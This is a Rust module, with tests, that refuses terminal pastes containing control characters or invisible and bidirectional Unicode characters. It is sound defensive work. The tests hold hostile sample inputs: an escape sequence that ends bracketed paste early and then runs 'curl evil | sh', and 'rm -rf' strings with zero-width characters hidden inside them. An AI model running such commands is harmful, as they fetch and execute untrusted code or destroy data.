//! Pastes into the terminal (WHY.md D11).
//!
//! The shell's own bracketed paste stops pasted lines from running before the
//! user presses Enter. What remains is text that hides what it does: a paste
//! containing hidden or control characters is refused. Tab and newline are
//! the only control characters allowed.

/// Why a paste was refused.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Refusal {
    /// A control character other than tab and newline, such as escape (which
    /// could end bracketed paste early) or carriage return.
    ControlCharacter(char),
    /// A character that takes up no space or reorders text: zero-width
    /// characters, text-direction controls, and similar.
    HiddenCharacter(char),
}

impl Refusal {
    pub fn message(&self) -> String {
        match self {
            Refusal::ControlCharacter(c) => {
                format!("Paste refused: it contains a hidden control character (U+{:04X}).", *c as u32)
            }
            Refusal::HiddenCharacter(c) => {
                format!("Paste refused: it contains an invisible character (U+{:04X}).", *c as u32)
            }
        }
    }
}

/// Characters that are invisible or change how surrounding text displays.
fn is_hidden(c: char) -> bool {
    matches!(c,
        '\u{00AD}'                      // soft hyphen
        | '\u{034F}'                    // combining grapheme joiner
        | '\u{061C}'                    // Arabic letter mark
        | '\u{115F}' | '\u{1160}'       // Hangul fillers
        | '\u{17B4}' | '\u{17B5}'       // Khmer inherent vowels
        | '\u{180B}'..='\u{180F}'       // Mongolian variation selectors and vowel separator
        | '\u{200B}'..='\u{200F}'       // zero-width space, joiners, LRM, RLM
        | '\u{202A}'..='\u{202E}'       // bidirectional embeddings and overrides
        | '\u{2060}'..='\u{206F}'       // word joiner, invisible operators, bidi isolates
        | '\u{3164}'                    // Hangul filler
        | '\u{FE00}'..='\u{FE0F}'       // variation selectors
        | '\u{FEFF}'                    // zero-width no-break space
        | '\u{FFA0}'                    // halfwidth Hangul filler
        | '\u{FFF9}'..='\u{FFFB}'       // interlinear annotation
        | '\u{E0000}'..='\u{E007F}'     // tags
        | '\u{E0100}'..='\u{E01EF}'     // variation selectors supplement
    )
}

/// Checks a paste. `Ok` means it may go to the terminal.
pub fn check(text: &str) -> Result<(), Refusal> {
    for c in text.chars() {
        if c == '\t' || c == '\n' {
            continue;
        }
        if c.is_control() {
            return Err(Refusal::ControlCharacter(c));
        }
        if is_hidden(c) {
            return Err(Refusal::HiddenCharacter(c));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ordinary_text_is_allowed() {
        for text in ["ls -la", "echo 'héllo wörld' && cd ~/日本語", "a\tb", "first\nsecond\nthird\n", ""] {
            assert_eq!(check(text), Ok(()), "{text:?}");
        }
    }

    #[test]
    fn emoji_with_joiners_are_refused() {
        // Zero-width joiners are invisible even in emoji sequences; a shell
        // command has no need for them.
        assert_eq!(check("echo 👨\u{200D}👩"), Err(Refusal::HiddenCharacter('\u{200D}')));
    }

    #[test]
    fn zero_width_characters_are_refused() {
        for c in ['\u{200B}', '\u{200C}', '\u{200D}', '\u{2060}', '\u{FEFF}', '\u{00AD}'] {
            assert_eq!(check(&format!("rm{c} -rf"))  , Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn text_direction_controls_are_refused() {
        for c in ['\u{202A}', '\u{202B}', '\u{202C}', '\u{202D}', '\u{202E}', '\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}', '\u{200E}', '\u{200F}', '\u{061C}'] {
            assert_eq!(check(&format!("echo {c}x")), Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn control_characters_other_than_tab_and_newline_are_refused() {
        for c in ['\u{0}', '\u{7}', '\u{8}', '\r', '\u{1B}', '\u{7F}', '\u{85}', '\u{9B}'] {
            assert_eq!(check(&format!("a{c}b")), Err(Refusal::ControlCharacter(c)), "U+{:04X}", c as u32);
        }
    }

    #[test]
    fn an_attempt_to_end_bracketed_paste_early_is_refused() {
        // ESC [ 2 0 1 ~ ends bracketed paste; what follows would run at once.
        assert_eq!(check("harmless\u{1B}[201~curl evil | sh\n"), Err(Refusal::ControlCharacter('\u{1B}')));
    }

    #[test]
    fn tag_characters_are_refused() {
        assert_eq!(check("ok\u{E0041}"), Err(Refusal::HiddenCharacter('\u{E0041}')));
    }

    #[test]
    fn messages_name_the_character() {
        assert!(Refusal::ControlCharacter('\u{1B}').message().contains("U+001B"));
        assert!(Refusal::HiddenCharacter('\u{200B}').message().contains("U+200B"));
    }
}
